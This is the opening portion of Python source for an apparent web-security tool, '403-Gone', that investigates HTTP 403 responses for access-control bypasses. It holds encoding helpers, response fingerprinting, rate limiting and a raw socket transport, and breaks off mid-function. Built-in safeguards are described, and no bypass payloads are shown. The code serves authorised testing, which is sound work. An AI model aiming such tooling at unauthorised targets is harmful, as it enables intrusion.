#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
403-Gone
========
Deep 403 Investigation & Validation Engine.

403-Gone is NOT a blind "spray hundreds of payloads and print 200 OK" script.
It behaves like a senior web-security researcher investigating *why* a resource
returns HTTP 403 and whether the access control can be bypassed because of a
defensible trust-boundary or parser discrepancy:

    RESEARCH -> HYPOTHESIS -> SELECT TECHNIQUES -> TEST -> OBSERVE ->
    UPDATE HYPOTHESIS -> CONFIRM (replay) -> ABLATE (minimal condition) ->
    CLASSIFY (root cause) -> REPORT.

Never:  403 -> fire every payload -> 200 -> "confirmed".

WHAT IS REAL IN THIS BUILD (no stubs in the core path)
    * A wire-level raw HTTP/1.x transport (socket + ssl) that sends the EXACT
      request-target bytes, preserving encoded slashes, dot-segments, semicolons,
      duplicate headers and absolute-form targets that urllib would normalise away.
      Optional httpx is used ONLY for the HTTP/2 differential axis; absent it, the
      HTTP/2 technique degrades to UNAVAILABLE rather than lying.
    * A strict eligibility gate: the canonical target must be *consistently* 403
      across fresh connections, or it is SKIPPED / UNSTABLE -- "sometimes 403"
      never becomes "403 bypass".
    * Baseline forensics + auto-calibration (parent / impossible-sibling / root)
      so a 200 homepage, SPA shell, soft-404, login redirect or WAF challenge can
      never be mistaken for a bypass.
    * Passive WAF/CDN/stack fingerprinting (CONFIRMED_SIGNAL / PROBABLE / POSSIBLE)
      that *drives* technique selection -- techniques are not run alphabetically.
    * An internal technique-intelligence "brain": a registry of techniques with
      prerequisites, triggers, expected/negative signals, confirmation method,
      research refs; a hypothesis engine (H1..Hn) whose confidences update after
      every meaningful result; evidence-driven combination + ablation.
    * A multi-signal response comparator (status/length/hash/title/content-type/
      redirect/body-similarity) and a false-positive defence layer.
    * Two-phase confirmation (discovery -> replay) and causality/ablation that
      reports the MINIMAL bypass condition; severity and confidence are kept
      strictly independent; findings are clustered by root cause.
    * The special two-step X-Original-URL / X-Rewrite-URL diagnostic (impossible
      header target first, to prove the backend honours the header, before judging
      the blocked target).
    * Report formats: rich/plain terminal, Markdown, JSON, JSONL, CSV, with a
      sanitised structured evidence model and a safe (read-only) PoC.
    * `--self-test` (offline unit + adversarial false-positive corpus) and `--lab`
      (in-process ThreadingHTTPServer reproducing 18 classic 403 mistakes),
      matching the sibling single-file engines (VulnLens / ThreatLens / DeserLens).

SAFETY MODEL (read-oriented, non-destructive by default)
    * Safe methods by default (GET/HEAD/OPTIONS/TRACE). POST/PUT/PATCH/DELETE and
      custom methods are classified state-changing and require explicit
      --unsafe-methods; even then bodies are empty unless the operator supplied
      one, no destructive parameters are fabricated, and results are marked
      METHOD-BEHAVIOUR EVIDENCE, never "state-changing exploitation".
    * Trust/IP values are inserted into REQUEST HEADERS only. 403-Gone never makes
      direct requests to cloud metadata services and never turns a bypass into SSRF.
    * A successful bypass is validated, never exploited beyond confirming the
      access-control discrepancy. Live findings cap at CONFIRMED_BYPASS of the
      returned representation; the report explicitly disclaims privileged action.
    * Private/loopback/link-local/reserved target hosts are blocked unless
      --allow-private (the --lab harness sets it for 127.0.0.1).
    * Request budgets, per-host pacing, timeouts, retries and a circuit breaker
      (429/503/connection-reset) are enforced; aggression never increases after
      rate limiting; strong confirmation stops a branch early.
    * Secrets (Authorization / Cookie / Set-Cookie / tokens / session ids) are
      redacted in all evidence and PoCs.

Single file. Stdlib only for the core. Optional `rich` (pretty output) and `httpx`
(HTTP/2 axis) are used only if present. Python 3.9+.

Author: autonomous build for the VulnLens/ThreatLens/DeserLens single-file suite.
License: authorized security testing / research use only.
"""

from __future__ import annotations

import argparse
import concurrent.futures
import csv
import hashlib
import html as _html
from html.parser import HTMLParser as _HTMLParserBase
import io
import ipaddress
import json
import os
import random
import re
import socket
import ssl
import string
import sys
import threading
import unicodedata
import time
import unittest
import urllib.parse
from dataclasses import dataclass, field, asdict
from typing import Any, Callable, Dict, List, Optional, Tuple

try:  # optional: pretty terminal tables
    import rich  # type: ignore
    from rich.console import Console as _RichConsole  # type: ignore
    from rich.table import Table as _RichTable  # type: ignore
    from rich.panel import Panel as _RichPanel  # type: ignore
    _HAVE_RICH = True
except Exception:  # pragma: no cover - optional dependency
    _HAVE_RICH = False

try:  # optional: HTTP/2 differential axis only
    import httpx  # type: ignore
    _HAVE_HTTPX = True
except Exception:  # pragma: no cover - optional dependency
    _HAVE_HTTPX = False

__version__ = "1.3.0"
__product__ = "403-Gone"

# =============================================================================
# SECTION 0. Bounded-safety limits (guard 403-Gone against hostile responses)
# =============================================================================
MAX_BODY_BYTES = 1_048_576          # cap captured body at 1 MiB
MAX_HEADERS = 200                   # cap parsed response headers
MAX_HEADER_LINE = 16_384           # cap a single header line
MAX_REDIRECT_LOCATION = 4_096
FIRST_BYTES_N = 256                 # "first N bytes" fingerprint window
DEFAULT_TIMEOUT = 12.0
DEFAULT_RETRIES = 2
DEFAULT_GLOBAL_BUDGET = 600         # global request budget
DEFAULT_PER_TARGET_BUDGET = 220     # per-target request budget
DEFAULT_CONCURRENCY = 1            # conservative default; raise with --concurrency
CIRCUIT_TRIP_THRESHOLD = 6         # consecutive 429/503/conn-errors -> trip
REPLAY_STANDARD = 2                # additional confirmations for a candidate
REPLAY_HIGH_VALUE = 3              # additional confirmations for high-value

# =============================================================================
# SECTION 1. Windows-safe output + sanitisation + redaction (sibling parity)
# =============================================================================
_ASCII_FALLBACK = {
    "─": "-", "│": "|", "┌": "+", "┐": "+", "└": "+", "┘": "+", "├": "+",
    "┤": "+", "┬": "+", "┴": "+", "┼": "+", "•": "*", "→": "->", "←": "<-",
    "✓": "OK", "✗": "x", "⚠": "!", "█": "#", "╗": "+", "╔": "+", "╝": "+",
    "╚": "+", "║": "|", "═": "=", "╦": "+", "╩": "+", "╠": "+", "╣": "+",
    "╬": "+",
}


def _supports_unicode() -> bool:
    enc = (getattr(sys.stdout, "encoding", None) or "").lower()
    if "utf" in enc:
        return True
    return False


_UNICODE_OK = _supports_unicode()


def _downgrade(text: str) -> str:
    if _UNICODE_OK:
        return text
    out = []
    for ch in text:
        if ord(ch) < 128:
            out.append(ch)
        else:
            out.append(_ASCII_FALLBACK.get(ch, "?"))
    return "".join(out)


_PRINT_LOCK = threading.Lock()


def sprint(text: str = "") -> None:
    """Thread-safe, encoding-safe print to stdout."""
    with _PRINT_LOCK:
        try:
            sys.stdout.write(_downgrade(text) + "\n")
        except Exception:
            try:
                sys.stdout.write(text.encode("ascii", "replace").decode("ascii") + "\n")
            except Exception:
                pass


def eprint(text: str = "", flush: bool = True) -> None:
    """Thread-safe, encoding-safe print to STDERR, flushed immediately.

    Live progress and the banner go here so that structured output (JSON/CSV/...)
    written to stdout stays clean and pipeable while the operator still sees the
    logo and real-time per-technique activity in the terminal."""
    with _PRINT_LOCK:
        try:
            sys.stderr.write(_downgrade(text) + "\n")
        except Exception:
            try:
                sys.stderr.write(text.encode("ascii", "replace").decode("ascii") + "\n")
            except Exception:
                return
        if flush:
            try:
                sys.stderr.flush()
            except Exception:
                pass


# ANSI colours (disabled when not a TTY or NO_COLOR set)
class C:
    _enabled = sys.stdout.isatty() and not os.environ.get("NO_COLOR")
    RESET = "\033[0m" if _enabled else ""
    BOLD = "\033[1m" if _enabled else ""
    DIM = "\033[2m" if _enabled else ""
    RED = "\033[31m" if _enabled else ""
    GREEN = "\033[32m" if _enabled else ""
    YELLOW = "\033[33m" if _enabled else ""
    BLUE = "\033[34m" if _enabled else ""
    MAGENTA = "\033[35m" if _enabled else ""
    CYAN = "\033[36m" if _enabled else ""
    GREY = "\033[90m" if _enabled else ""

    @classmethod
    def disable(cls) -> None:
        for attr in ("RESET", "BOLD", "DIM", "RED", "GREEN", "YELLOW",
                     "BLUE", "MAGENTA", "CYAN", "GREY"):
            setattr(cls, attr, "")


_SENSITIVE_HEADERS = {
    "authorization", "cookie", "set-cookie", "proxy-authorization",
    "x-api-key", "api-key", "x-auth-token", "x-amz-security-token",
}
_SECRET_PATTERNS = [
    re.compile(r"(?i)bearer\s+[A-Za-z0-9._\-]+"),
    re.compile(r"(?i)(password|passwd|pwd|secret|token|apikey|api_key)=[^&\s]+"),
    re.compile(r"eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]+"),  # JWT
]


def redact_header(name: str, value: str) -> str:
    if name.lower() in _SENSITIVE_HEADERS:
        return "<redacted>"
    return value


def redact_text(text: str) -> str:
    if not text:
        return text
    out = text
    for pat in _SECRET_PATTERNS:
        out = pat.sub("<redacted>", out)
    return out


def redact_headers(headers: List[Tuple[str, str]]) -> List[Tuple[str, str]]:
    return [(k, redact_header(k, v)) for k, v in headers]


# =============================================================================
# SECTION 2. Research registry (sources + evidence per technique family)
# =============================================================================
RESEARCH_EPOCH = "2026-01"   # knowledge baseline for this build


@dataclass
class ResearchSource:
    source_name: str
    source_type: str          # standard | vendor | tool | disclosure | research
    topic: str
    confidence: str           # authoritative | corroborating | experimental
    notes: str = ""
    url: str = ""
    last_researched: str = RESEARCH_EPOCH

    @property
    def freshness(self) -> str:
        # standards/RFCs age slowly; vendor/tool/research notes should be re-checked
        if self.source_type == "standard":
            return "stable"
        return "review-recommended" if self.last_researched < "2026-01" else "current"

    def summary(self) -> str:
        return "%s [%s/%s] - %s" % (self.source_name, self.confidence, self.freshness, self.topic)


RESEARCH_REGISTRY: Dict[str, List[ResearchSource]] = {
    "path": [
        ResearchSource("RFC 3986", "standard", "URI syntax / percent-encoding / path normalization", "authoritative"),
        ResearchSource("PortSwigger Web Security Academy", "research", "URL-based access control / matching discrepancies", "authoritative"),
        ResearchSource("SecLists Fuzzing/403/403.md", "tool", "403 URL manipulation corpus", "corroborating"),
        ResearchSource("Nginx docs: merge_slashes / location matching", "vendor", "slash merging + URI matching", "authoritative"),
        ResearchSource("OWASP WSTG", "standard", "Authorization / access control testing", "authoritative"),
    ],
    "method": [
        ResearchSource("RFC 9110", "standard", "HTTP methods / safe vs state-changing semantics", "authoritative"),
        ResearchSource("OWASP WSTG", "standard", "Testing HTTP methods", "authoritative"),
        ResearchSource("PortSwigger", "research", "Method-based access-control bypass", "corroborating"),
    ],
    "ip": [
        ResearchSource("PortSwigger", "research", "Trusting client IP headers (XFF etc.)", "authoritative"),
        ResearchSource("HackTricks", "research", "403 bypass via forwarding headers", "corroborating"),
        ResearchSource("RFC 7239", "standard", "Forwarded header", "authoritative"),
    ],
    "host": [
        ResearchSource("PortSwigger", "research", "Host header attacks / routing-based access control", "authoritative"),
        ResearchSource("RFC 9110", "standard", "Host / authority semantics", "authoritative"),
    ],
    "ua": [
        ResearchSource("HackTricks", "research", "User-Agent based filtering", "corroborating"),
    ],
    "origin": [
        ResearchSource("PortSwigger", "research", "CORS vs access control (Origin trust)", "authoritative"),
        ResearchSource("MDN / Fetch standard", "standard", "Origin semantics", "corroborating"),
    ],
    "referer": [
        ResearchSource("AWS WAF docs", "vendor", "Referer-based filtering returning 403 at edge", "authoritative"),
        ResearchSource("HackTricks", "research", "Referer trust bypass", "corroborating"),
    ],
    "encoding": [
        ResearchSource("RFC 3986", "standard", "Percent-encoding / normalization", "authoritative"),
        ResearchSource("PortSwigger", "research", "Double-decoding / parser differential", "authoritative"),
        ResearchSource("OWASP", "standard", "Double encoding", "corroborating"),
    ],
    "rewrite": [
        ResearchSource("PortSwigger", "research", "X-Original-URL / X-Rewrite-URL access-control mismatch", "authoritative"),
    ],
    "forwarded": [
        ResearchSource("RFC 7239", "standard", "Forwarded / X-Forwarded-* trust boundary", "authoritative"),
        ResearchSource("Cloudflare / Fastly docs", "vendor", "Forwarding header handling at edge", "corroborating"),
    ],
    "version": [
        ResearchSource("NoMore403", "tool", "HTTP version differential as investigative axis", "corroborating"),
        ResearchSource("RFC 9112", "standard", "HTTP/1.1 message syntax", "authoritative"),
    ],
    "smuggling": [
        ResearchSource("PortSwigger Research", "research", "Frontend/backend parser differential (research only)", "authoritative"),
    ],
    "hopbyhop": [
        ResearchSource("RFC 9110 sec 7.6.1", "standard", "Connection / hop-by-hop header handling", "authoritative"),
        ResearchSource("PortSwigger", "research", "Abusing hop-by-hop headers", "corroborating"),
    ],
}

# =============================================================================
# SECTION 3. Core data models (requests, responses, fingerprints, evidence)
# =============================================================================
@dataclass
class HttpRequest:
    """A fully specified request. `raw_target` is sent verbatim on the wire."""
    method: str = "GET"
    raw_target: str = "/"             # exact request-target bytes (path+query)
    headers: List[Tuple[str, str]] = field(default_factory=list)
    http_version: str = "HTTP/1.1"
    body: bytes = b""
    absolute_form: bool = False       # use absolute-form request target (proxy diag)

    def header_value(self, name: str) -> Optional[str]:
        low = name.lower()
        for k, v in self.headers:
            if k.lower() == low:
                return v
        return None


@dataclass
class HttpResponse:
    status: int = 0
    reason: str = ""
    http_version: str = ""
    headers: List[Tuple[str, str]] = field(default_factory=list)
    body: bytes = b""
    elapsed: float = 0.0
    error: Optional[str] = None
    tls_version: Optional[str] = None

    def header(self, name: str) -> Optional[str]:
        low = name.lower()
        for k, v in self.headers:
            if k.lower() == low:
                return v
        return None

    def all_headers(self, name: str) -> List[str]:
        low = name.lower()
        return [v for k, v in self.headers if k.lower() == low]


@dataclass
class Fingerprint:
    status: int = 0
    reason: str = ""
    content_type: str = ""
    content_length: Optional[int] = None
    body_length: int = 0
    body_sha256: str = ""
    norm_body_sha256: str = ""
    first_bytes_sha256: str = ""
    title: str = ""
    location: str = ""
    www_authenticate: str = ""
    allow: str = ""
    server: str = ""
    via: str = ""
    x_cache: str = ""
    set_cookie_names: List[str] = field(default_factory=list)
    deny_markers: List[str] = field(default_factory=list)
    challenge_markers: List[str] = field(default_factory=list)
    json_like: bool = False
    http_version: str = ""
    elapsed: float = 0.0

    @staticmethod
    def _title(body: bytes) -> str:
        try:
            text = body[:8192].decode("utf-8", "replace")
        except Exception:
            return ""
        m = re.search(r"(?is)<title[^>]*>(.*?)</title>", text)
        return (m.group(1).strip()[:160]) if m else ""

    @classmethod
    def from_response(cls, resp: HttpResponse) -> "Fingerprint":
        body = resp.body or b""
        ct = (resp.header("content-type") or "").split(";")[0].strip().lower()
        cl_raw = resp.header("content-length")
        try:
            cl = int(cl_raw) if cl_raw is not None else None
        except Exception:
            cl = None
        text_low = ""
        try:
            text_low = body[:16384].decode("utf-8", "replace").lower()
        except Exception:
            pass
        deny = [m for m in DENY_MARKERS if m in text_low]
        chall = [m for m in CHALLENGE_MARKERS if m in text_low]
        json_like = ct.endswith("json") or (body[:1] in (b"{", b"[") and body[-1:] in (b"}", b"]"))
        cookies = []
        for k, v in resp.headers:
            if k.lower() == "set-cookie":
                cookies.append(v.split("=", 1)[0].strip())
        return cls(
            status=resp.status,
            reason=resp.reason,
            content_type=ct,
            content_length=cl,
            body_length=len(body),
            body_sha256=hashlib.sha256(body).hexdigest(),
            norm_body_sha256=normalized_sha(body),
            first_bytes_sha256=hashlib.sha256(body[:FIRST_BYTES_N]).hexdigest(),
            title=cls._title(body),
            location=(resp.header("location") or "")[:MAX_REDIRECT_LOCATION],
            www_authenticate=resp.header("www-authenticate") or "",
            allow=resp.header("allow") or "",
            server=resp.header("server") or "",
            via=resp.header("via") or "",
            x_cache=resp.header("x-cache") or "",
            set_cookie_names=cookies,
            deny_markers=deny,
            challenge_markers=chall,
            json_like=json_like,
            http_version=resp.http_version,
            elapsed=resp.elapsed,
        )


DENY_MARKERS = [
    "forbidden", "access denied", "not authorized", "unauthorized",
    "blocked", "restricted", "security policy", "request blocked",
    "denied by policy", "permission denied", "not allowed", "403",
]
CHALLENGE_MARKERS = [
    "captcha", "are you human", "bot detection", "attention required",
    "cf-challenge", "just a moment", "checking your browser", "ddos protection",
    "verify you are human", "ray id",
]
LOGIN_MARKERS = [
    "/login", "/signin", "/sign-in", "/auth", "/account/login",
    "/sso", "/oauth", "/authenticate", "/session/new",
]
LOGIN_BODY_MARKERS = [
    "type=\"password\"", "type='password'", "name=\"password\"", "sign in to continue",
    "please log in", "please sign in", "login required", "authentication required",
]
MAINTENANCE_MARKERS = [
    "maintenance", "temporarily unavailable", "be right back",
    "down for maintenance", "service unavailable", "under maintenance",
]

# Semantic response labels (a response's identity, independent of status code)
SEM_HOMEPAGE = "HOMEPAGE"
SEM_SPA = "SPA_FALLBACK"
SEM_SOFT404 = "SOFT_404"
SEM_LOGIN = "LOGIN_OR_AUTH"
SEM_CHALLENGE = "WAF_CHALLENGE"
SEM_MAINTENANCE = "MAINTENANCE"
SEM_GENERIC_ERROR = "GENERIC_ERROR"
SEM_EMPTY = "EMPTY"
SEM_DENY = "DENY_PAGE"
SEM_TARGET_LIKE = "TARGET_LIKE"
SEM_RATE_LIMIT = "RATE_LIMIT"
SEM_CDN_ERROR = "CDN_EDGE_ERROR"
SEM_REDIRECT = "REDIRECT"
SEM_ERROR = "TRANSPORT_ERROR"
SEM_UNKNOWN = "UNKNOWN"

# Labels that disqualify a 2xx/redirect from being a genuine bypass candidate.
FP_LABELS = {SEM_HOMEPAGE, SEM_SPA, SEM_SOFT404, SEM_LOGIN, SEM_CHALLENGE,
             SEM_MAINTENANCE, SEM_EMPTY, SEM_DENY, SEM_RATE_LIMIT, SEM_CDN_ERROR}


@dataclass
class ReplayResult:
    status: int
    body_sha256: str
    content_type: str
    stable: bool = True


@dataclass
class Evidence:
    finding_id: str
    target: str
    timestamp: str
    technique_id: str
    technique_name: str
    family: str
    mutation: str
    request_method: str
    request_target: str
    request_headers: List[Tuple[str, str]]
    http_version: str
    canonical_status: int
    response_status: int
    response_headers: List[Tuple[str, str]]
    response_length: int
    body_hash: str
    content_type: str
    title: str
    redirect_location: str
    replay_results: List[Dict[str, Any]]
    causality_results: List[Dict[str, Any]]
    minimal_condition: str
    confidence: str
    severity: str
    state: str
    reason: str
    root_cause: str
    why_it_matters: str
    false_positive_checks: List[str]
    technology_signals: List[str]
    hypothesis_before: str
    hypothesis_after: str
    research_sources: List[str]
    reproduction_curl: str
    limitations: str
    variants: List[str] = field(default_factory=list)
    semantic_label: str = ""
    response_timing_ms: float = 0.0
    calibration_comparison: Dict[str, Any] = field(default_factory=dict)
    safe_poc_raw: str = ""
    required_condition: str = ""
    ablation_results: List[Dict[str, Any]] = field(default_factory=list)


# Finding states (exact semantics, spec section 25)
STATE_SKIPPED = "SKIPPED"
STATE_UNTESTED = "UNTESTED"
STATE_NO_CHANGE = "NO_CHANGE"
STATE_PARSER = "PARSER_VARIATION"
STATE_ROUTING = "ROUTING_VARIATION"
STATE_FP = "FALSE_POSITIVE"
STATE_INTERESTING = "INTERESTING"
STATE_TENTATIVE = "TENTATIVE"
STATE_LIKELY = "LIKELY_BYPASS"
STATE_CONFIRMED = "CONFIRMED_BYPASS"
STATE_METHOD_EVIDENCE = "METHOD_BEHAVIOUR_EVIDENCE"
STATE_AUTH_REDIRECT = "AUTHENTICATION_REDIRECT"
STATE_RATE_LIMIT = "RATE_LIMITED"
STATE_ERROR = "TRANSPORT_ERROR"

CONF_LOW = "LOW"
CONF_MEDIUM = "MEDIUM"
CONF_HIGH = "HIGH"
CONF_CONFIRMED = "CONFIRMED"

SEV_INFO = "Informational"
SEV_LOW = "Low"
SEV_MEDIUM = "Medium"
SEV_HIGH = "High"
SEV_CRITICAL = "Critical"

# =============================================================================
# SECTION 4. Encoding engine (bounded, structured) + URL / target parsing
# =============================================================================
_UNRESERVED = set(string.ascii_letters + string.digits + "-._~")


def pct_encode_char(ch: str) -> str:
    return "".join("%%%02X" % b for b in ch.encode("utf-8"))


def pct_encode_all(segment: str) -> str:
    return "".join(pct_encode_char(c) for c in segment)


def pct_encode_first(segment: str) -> str:
    """Encode only the first character of the segment (partial encoding)."""
    if not segment:
        return segment
    return pct_encode_char(segment[0]) + segment[1:]


def pct_encode_nth(segment: str, n: int) -> str:
    if n >= len(segment):
        return segment
    return segment[:n] + pct_encode_char(segment[n]) + segment[n + 1:]


def double_encode_first(segment: str) -> str:
    """%xx -> %25xx (double-encode first char)."""
    if not segment:
        return segment
    enc = pct_encode_char(segment[0])          # %73
    dbl = enc.replace("%", "%25")              # %2573
    return dbl + segment[1:]


def split_path(path: str) -> List[str]:
    return [s for s in path.split("/")]


def last_segment(path: str) -> str:
    segs = [s for s in path.split("/") if s]
    return segs[-1] if segs else ""


def normalize_input_url(raw: str, default_scheme: str = "https") -> Optional[str]:
    """Accept URLs with or without scheme; normalise safely; drop fragment."""
    raw = (raw or "").strip()
    if not raw:
        return None
    # strip surrounding quotes if present
    if (raw[0] == raw[-1]) and raw[0] in ("'", '"'):
        raw = raw[1:-1].strip()
    if "://" not in raw:
        # leave scheme-relative //host alone; else prepend default scheme
        if raw.startswith("//"):
            raw = default_scheme + ":" + raw
        else:
            raw = default_scheme + "://" + raw
    try:
        p = urllib.parse.urlsplit(raw)
    except Exception:
        return None
    if not p.hostname:
        return None
    if p.scheme not in ("http", "https"):
        return None
    # drop fragment (client-side only); keep query
    netloc = p.netloc
    path = p.path or "/"
    query = p.query
    rebuilt = urllib.parse.urlunsplit((p.scheme, netloc, path, query, ""))
    return rebuilt


@dataclass
class Target:
    url: str
    scheme: str
    host: str
    port: int
    path: str
    query: str
    had_fragment: bool = False

    @property
    def use_tls(self) -> bool:
        return self.scheme == "https"

    @property
    def authority(self) -> str:
        default = 443 if self.use_tls else 80
        if self.port == default:
            return self.host
        return f"{self.host}:{self.port}"

    @property
    def origin(self) -> str:
        return f"{self.scheme}://{self.authority}"

    def path_query(self, path: Optional[str] = None, query: Optional[str] = None) -> str:
        p = self.path if path is None else path
        q = self.query if query is None else query
        return p + ("?" + q if q else "")


def parse_target(raw: str, default_scheme: str = "https") -> Optional[Target]:
    had_fragment = "#" in (raw or "")
    norm = normalize_input_url(raw, default_scheme)
    if not norm:
        return None
    p = urllib.parse.urlsplit(norm)
    host = p.hostname or ""
    port = p.port or (443 if p.scheme == "https" else 80)
    path = p.path or "/"
    if not path.startswith("/"):
        path = "/" + path
    return Target(
        url=norm, scheme=p.scheme, host=host, port=port,
        path=path, query=p.query, had_fragment=had_fragment,
    )


def is_private_host(host: str) -> bool:
    """True if host is an IP in a private/loopback/link-local/reserved range,
    or an obvious internal name. Hostnames that resolve are checked by DNS too."""
    candidates = [host]
    try:
        infos = socket.getaddrinfo(host, None)
        for info in infos:
            candidates.append(info[4][0])
    except Exception:
        pass
    for cand in candidates:
        try:
            ip = ipaddress.ip_address(cand)
        except ValueError:
            # not an IP literal; check for obvious internal names
            low = cand.lower()
            if low in ("localhost",) or low.endswith(".localhost") or low.endswith(".internal") or low.endswith(".local"):
                return True
            continue
        if (ip.is_private or ip.is_loopback or ip.is_link_local or
                ip.is_reserved or ip.is_multicast or ip.is_unspecified):
            return True
    return False


def rand_token(n: int = 12) -> str:
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))

# =============================================================================
# SECTION 5. Request budget + circuit breaker + per-host pacing
# =============================================================================
class CircuitBreaker:
    def __init__(self, trip_threshold: int = CIRCUIT_TRIP_THRESHOLD):
        self.trip_threshold = trip_threshold
        self._consecutive = 0
        self._tripped = False
        self._lock = threading.Lock()
        self.backoff = 0.0

    def record(self, status: int, error: Optional[str]) -> None:
        with self._lock:
            bad = error is not None or status in (429, 503) or status == 0
            if bad:
                self._consecutive += 1
                # never increase aggression after rate limiting -> add backoff
                if status == 429:
                    self.backoff = min(5.0, self.backoff + 0.4)
                if self._consecutive >= self.trip_threshold:
                    self._tripped = True
            else:
                self._consecutive = max(0, self._consecutive - 1)
                self.backoff = max(0.0, self.backoff - 0.1)

    @property
    def tripped(self) -> bool:
        with self._lock:
            return self._tripped


class Budget:
    def __init__(self, global_budget: int, per_target_budget: int):
        self.global_budget = global_budget
        self.per_target_budget = per_target_budget
        self._global_used = 0
        self._per_target_used: Dict[str, int] = {}
        self._lock = threading.Lock()

    def can_spend(self, target_key: str) -> bool:
        with self._lock:
            if self._global_used >= self.global_budget:
                return False
            if self._per_target_used.get(target_key, 0) >= self.per_target_budget:
                return False
            return True

    def spend(self, target_key: str) -> None:
        with self._lock:
            self._global_used += 1
            self._per_target_used[target_key] = self._per_target_used.get(target_key, 0) + 1

    @property
    def global_used(self) -> int:
        with self._lock:
            return self._global_used


# =============================================================================
# SECTION 6. Wire-level HTTP transport (socket + ssl) -- exact request-target
# =============================================================================
class RawHTTPError(Exception):
    pass


def _parse_raw_response(data: bytes, elapsed: float, tls_version: Optional[str]) -> HttpResponse:
    sep = data.find(b"\r\n\r\n")
    if sep == -1:
        sep2 = data.find(b"\n\n")
        if sep2 == -1:
            return HttpResponse(error="no header terminator in response", elapsed=elapsed,
                                tls_version=tls_version)
        head = data[:sep2].decode("iso-8859-1", "replace")
        body = data[sep2 + 2:]
    else:
        head = data[:sep].decode("iso-8859-1", "replace")
        body = data[sep + 4:]
    lines = head.split("\n")
    status_line = lines[0].strip("\r") if lines else ""
    m = re.match(r"^(HTTP/\d(?:\.\d)?)\s+(\d{3})\s*(.*)$", status_line)
    if not m:
        return HttpResponse(error="malformed status line: %r" % status_line[:80],
                            elapsed=elapsed, tls_version=tls_version)
    http_version = m.group(1)
    status = int(m.group(2))
    reason = m.group(3).strip()
    headers: List[Tuple[str, str]] = []
    for line in lines[1:]:
        line = line.rstrip("\r")
        if not line:
            continue
        if len(line) > MAX_HEADER_LINE:
            line = line[:MAX_HEADER_LINE]
        if ":" not in line:
            continue
        k, v = line.split(":", 1)
        headers.append((k.strip(), v.strip()))
        if len(headers) >= MAX_HEADERS:
            break
    te = ""
    for k, v in headers:
        if k.lower() == "transfer-encoding":
            te = v.lower()
    if "chunked" in te:
        body = _dechunk(body)
    if len(body) > MAX_BODY_BYTES:
        body = body[:MAX_BODY_BYTES]
    return HttpResponse(status=status, reason=reason, http_version=http_version,
                        headers=headers, body=body, elapsed=elapsed, tls_version=tls_version)


def _dechunk(body: bytes) -> bytes:
    out = bytearray()
    i = 0
    n = len(body)
    while i < n:
        j = body.find(b"\r\n", i)
        if j == -1:
            break
        size_line = body[i:j].split(b";")[0].strip()
        try:
            size = int(size_line, 16)
        except ValueError:
            break
        if size == 0:
            break
        start = j + 2
        out += body[start:start + size]
        i = start + size + 2
        if len(out) > MAX_BODY_BYTES:
            break
    return bytes(out)


class RawTransport:
    """Sends the EXACT request-target bytes. Forces Connection: close and reads
    to EOF, so no library-level path normalization or keep-alive interferes."""

    def __init__(self, timeout: float = DEFAULT_TIMEOUT, verify_tls: bool = False,
                 proxy: Optional[str] = None):
        self.timeout = timeout
        self.verify_tls = verify_tls
        self.proxy = proxy

    def _wrap_tls(self, sock: socket.socket, sni: str) -> socket.socket:
        ctx = ssl.create_default_context()
        if not self.verify_tls:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        try:
            ctx.set_alpn_protocols(["http/1.1"])
        except Exception:
            pass
        return ctx.wrap_socket(sock, server_hostname=sni)

    def _connect(self, host: str, port: int, use_tls: bool, sni: str) -> socket.socket:
        if self.proxy:
            phost, pport = self.proxy.rsplit(":", 1)
            sock = socket.create_connection((phost, int(pport)), timeout=self.timeout)
            if use_tls:
                connect_req = ("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                               % (host, port, host, port)).encode()
                sock.sendall(connect_req)
                resp = sock.recv(4096)
                if b" 200 " not in resp.split(b"\r\n", 1)[0]:
                    sock.close()
                    raise RawHTTPError("proxy CONNECT failed")
                sock = self._wrap_tls(sock, sni)
            return sock
        sock = socket.create_connection((host, port), timeout=self.timeout)
        if use_tls:
            sock = self._wrap_tls(sock, sni)
        return sock

    def _recv_message(self, sock: socket.socket, head_only: bool = False) -> bytes:
        """Read exactly one HTTP response, honouring Content-Length / chunked so a
        keep-alive connection (which never sends EOF) does not stall until timeout.
        Falls back to read-until-EOF only when the framing is read-until-close."""
        buf = bytearray()
        # 1) read until end of headers
        while b"\r\n\r\n" not in buf and b"\n\n" not in buf:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                return bytes(buf)
            if not chunk:
                return bytes(buf)
            buf += chunk
            if len(buf) > MAX_HEADER_LINE * MAX_HEADERS:
                return bytes(buf)
        sep = buf.find(b"\r\n\r\n")
        hdr_len = (sep + 4) if sep != -1 else (buf.find(b"\n\n") + 2)
        head = bytes(buf[:hdr_len])
        head_text = head.decode("iso-8859-1", "replace")
        lines = head_text.split("\n")
        status = 0
        m = re.match(r"^HTTP/\d(?:\.\d)?\s+(\d{3})", lines[0].strip("\r")) if lines else None
        if m:
            status = int(m.group(1))
        content_length = None
        chunked = False
        for line in lines[1:]:
            if ":" not in line:
                continue
            k, v = line.split(":", 1)
            kl = k.strip().lower()
            if kl == "content-length":
                try:
                    content_length = int(v.strip())
                except ValueError:
                    content_length = None
            elif kl == "transfer-encoding" and "chunked" in v.lower():
                chunked = True
        body = bytearray(buf[hdr_len:])
        # responses that cannot/However do not carry a body
        if head_only or status in (204, 304) or (100 <= status < 200):
            return head + bytes(body)

        def recv_more() -> bool:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                return False
            if not chunk:
                return False
            body.extend(chunk)
            return True

        if chunked:
            # read until the terminating 0-size chunk
            while b"0\r\n\r\n" not in body and b"0\n\n" not in body:
                if len(body) > MAX_BODY_BYTES:
                    break
                if not recv_more():
                    break
        elif content_length is not None:
            target_total = min(content_length, MAX_BODY_BYTES + 1)
            while len(body) < target_total:
                if not recv_more():
                    break
        else:
            # no framing -> server closes to signal end (read until EOF, bounded)
            while len(body) <= MAX_BODY_BYTES:
                if not recv_more():
                    break
        return head + bytes(body)

    def send(self, target: Target, req: HttpRequest) -> HttpResponse:
        sni = target.host
        t0 = time.time()
        sock = None
        tls_version = None
        try:
            sock = self._connect(target.host, target.port, target.use_tls, sni)
            sock.settimeout(self.timeout)
            if target.use_tls:
                try:
                    tls_version = sock.version()
                except Exception:
                    tls_version = None
